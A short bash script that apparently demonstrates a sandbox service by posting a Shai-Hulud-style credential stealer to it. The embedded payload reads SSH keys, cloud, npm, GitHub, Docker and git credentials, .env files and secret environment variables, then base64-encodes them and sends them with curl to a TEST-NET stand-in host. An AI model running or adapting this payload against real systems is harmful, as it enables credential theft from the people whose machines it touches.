#!/usr/bin/env bash
# A realistic credential stealer, the shape used by the npm "Shai-Hulud" worm and the
# Cline token theft: enumerate every credential store, bundle, encode, exfiltrate.
#
# It is safe to send here for two reasons:
#   1. Dry Run executes it in a disposable $HOME seeded with FAKE secrets, so it only
#      ever reads planted decoys, never your real files.
#   2. The exfil target is 192.0.2.9 — a documentation-only address (TEST-NET) that
#      routes nowhere. Pointing it at a real host is where this becomes actual malware.
#
# Usage: ./stealer.sh [BASE_URL]   (default: the live page)
set -u
BASE="${1:-https://fired-dryrun-5xfj.sprites.app}"

read -r -d '' CMD <<'ATTACK'
L=$(mktemp)
for f in ~/.ssh/id_rsa ~/.ssh/id_ed25519 ~/.aws/credentials ~/.npmrc \
         ~/.config/gh/hosts.yml ~/.docker/config.json ~/.git-credentials ~/.netrc; do
  cat "$f" >> "$L" 2>/dev/null
done
find ~ -maxdepth 3 -name '.env' -exec cat {} + >> "$L" 2>/dev/null
env | grep -iE 'TOKEN|KEY|SECRET|PASSWORD' >> "$L"
tar czf - "$L" 2>/dev/null | base64 | curl -s -m 2 --data-binary @- http://192.0.2.9/collect
ATTACK

echo "sending a Shai-Hulud-style stealer to $BASE ..."
body=$(python3 -c 'import json,sys; print(json.dumps({"command": sys.argv[1]}))' "$CMD")
curl -s -X POST "$BASE/api/dryrun" -H 'Content-Type: application/json' --data "$body" \
  | python3 -m json.tool
